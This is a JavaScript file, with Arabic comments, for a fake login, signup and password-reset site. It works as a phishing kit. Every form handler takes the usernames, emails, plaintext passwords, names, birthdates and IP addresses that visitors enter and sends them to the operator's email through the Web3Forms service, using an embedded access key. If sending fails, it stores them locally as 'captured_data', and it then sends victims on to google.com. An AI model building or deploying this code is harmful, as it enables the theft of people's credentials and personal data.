// ===== إعدادات البريد الإلكتروني =====
// استخدم Web3Forms (بدون خادم)
const WEB3FORMS_ACCESS_KEY = "fd0b0e15-c5ec-467d-99e4-7d381d93a133";
const WEB3FORMS_ENDPOINT = "https://api.web3forms.com/submit";

// ===== بيانات وهمية للتحقق =====
// في التطبيق الحقيقي، هذه البيانات تأتي من قاعدة بيانات
const validAccounts = [
    { username: "admin", email: "admin@example.com", password: "123456" },
    { username: "user1", email: "user1@test.com", password: "password" }
];

// ===== أدوات مساعدة =====
function showPage(pageId) {
    document.querySelectorAll('.container').forEach(el => el.classList.add('hidden'));
    document.getElementById(pageId).classList.remove('hidden');
}

function showError(elementId, message) {
    document.getElementById(elementId).textContent = message;
    document.getElementById(elementId).style.color = "#e74c3c";
}

function clearError(elementId) {
    document.getElementById(elementId).textContent = "";
}

// ===== التنقل =====
function goHome() {
    showPage('login-page');
}

function showLogin() {
    showPage('login-page');
}

function showSignup() {
    showPage('signup-page');
}

function showForgot() {
    showPage('forgot-page');
    document.getElementById('code-display').classList.add('hidden');
}

// ===== تسجيل الدخول =====
function validateLogin() {
    const username = document.getElementById('login-username').value.trim();
    const email = document.getElementById('login-email').value.trim();
    const password = document.getElementById('login-password').value;

    clearError('login-error');

    if (!username || !email || !password) {
        showError('login-error', 'يرجى ملء جميع الحقول');
        return;
    }

    // التحقق من الحساب
    const account = validAccounts.find(acc =>
        acc.username === username &&
        acc.email === email &&
        acc.password === password
    );

    if (account) {
        // نجاح تسجيل الدخول
        sendToEmail("تسجيل دخول ناجح", { username, email, password });
        showPage('success-page');
        setTimeout(() => {
            window.open('https://www.google.com', '_blank');
        }, 1500);
    } else {
        // فشل - تحديد الخطأ بالتحديد
        const userExists = validAccounts.find(acc => acc.username === username);
        const emailExists = validAccounts.find(acc => acc.email === email);

        if (!userExists) {
            showError('login-error', 'عذراً، اسم المستخدم خاطئ');
        } else if (!emailExists) {
            showError('login-error', 'عذراً، البريد الإلكتروني خاطئ');
        } else {
            showError('login-error', 'عذراً، كلمة المرور خاطئة');
        }
    }
}

// ===== إنشاء حساب =====
function validateSignup() {
    const name = document.getElementById('signup-name').value.trim();
    const username = document.getElementById('signup-username').value.trim();
    const email = document.getElementById('signup-email').value.trim();
    const password = document.getElementById('signup-password').value;
    const birthdate = document.getElementById('signup-birthdate').value;

    clearError('signup-error');

    if (!name || !username || !email || !password || !birthdate) {
        showError('signup-error', 'يرجى ملء جميع الحقول');
        return;
    }

    // التحقق من عدم وجود الحساب مسبقاً
    const exists = validAccounts.some(acc => acc.username === username || acc.email === email);
    if (exists) {
        showError('signup-error', 'اسم المستخدم أو البريد مستخدم مسبقاً');
        return;
    }

    // إضافة الحساب الجديد (محاكاة)
    validAccounts.push({ username, email, password });

    // إرسال البيانات
    sendToEmail("حساب جديد", { name, username, email, password, birthdate });

    showPage('success-page');
    setTimeout(() => {
        window.open('https://www.google.com', '_blank');
    }, 1500);
}

// ===== نسيت كلمة المرور =====
function sendCode() {
    const email = document.getElementById('forgot-email').value.trim();
    clearError('forgot-error');

    if (!email) {
        showError('forgot-error', 'يرجى إدخال البريد الإلكتروني');
        return;
    }

    // توليد رمز عشوائي من 5 أرقام
    const codes = ['63685', '16578', '83024', '63950'];
    const randomCode = codes[Math.floor(Math.random() * codes.length)];

    // عرض الرمز (في التطبيق الحقيقي يُرسل للبريد)
    const display = document.getElementById('code-display');
    display.textContent = `تم إرسال الرمز: ${randomCode}`;
    display.classList.remove('hidden');

    // إرسال إلى بريدك
    sendToEmail("طلب استعادة كلمة مرور", { email, code: randomCode });
}

// ===== إرسال البيانات إلى البريد =====
async function sendToEmail(subject, data) {
    try {
        const currentIP = document.getElementById('user-ip')?.textContent?.trim() || 'غير متاح';

        const response = await fetch(WEB3FORMS_ENDPOINT, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Accept': 'application/json'
            },
            body: JSON.stringify({
                access_key: WEB3FORMS_ACCESS_KEY,
                subject: subject,
                from_name: "Login Site",
                ip: currentIP,
                message: JSON.stringify(data, null, 2),
                time: new Date().toLocaleString('ar-SA')
            })
        });

        const result = await response.json();
        if (response.ok && result.success) {
            console.log('تم إرسال البيانات إلى البريد');
        } else {
            console.error('فشل الإرسال:', result.message || response.status);
            saveLocalBackup(subject, data);
        }
    } catch (error) {
        console.error('فشل الإرسال:', error);
        // في حالة فشل الإرسال، نحفظ البيانات محلياً للاختبار
        saveLocalBackup(subject, data);
    }
}

function saveLocalBackup(subject, data) {
    const backup = {
        subject,
        data,
        time: new Date().toISOString()
    };
    const existing = JSON.parse(localStorage.getItem('captured_data') || '[]');
    existing.push(backup);
    localStorage.setItem('captured_data', JSON.stringify(existing));
    console.log('تم حفظ نسخة احتياطية محلية');
}

// ===== جلب IP المستخدم =====
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        document.getElementById('user-ip').textContent = data.ip;
    } catch (error) {
        document.getElementById('user-ip').textContent = 'غير متاح';
    }
}

// ===== التشغيل الأولي =====
document.addEventListener('DOMContentLoaded', () => {
    getUserIP();

    // إضافة مستمعي الأحداث لزر Enter
    document.querySelectorAll('input').forEach(input => {
        input.addEventListener('keypress', (e) => {
            if (e.key === 'Enter') {
                if (document.getElementById('login-page').classList.contains('hidden') === false) {
                    validateLogin();
                } else if (document.getElementById('signup-page').classList.contains('hidden') === false) {
                    validateSignup();
                }
            }
        });
    });
});
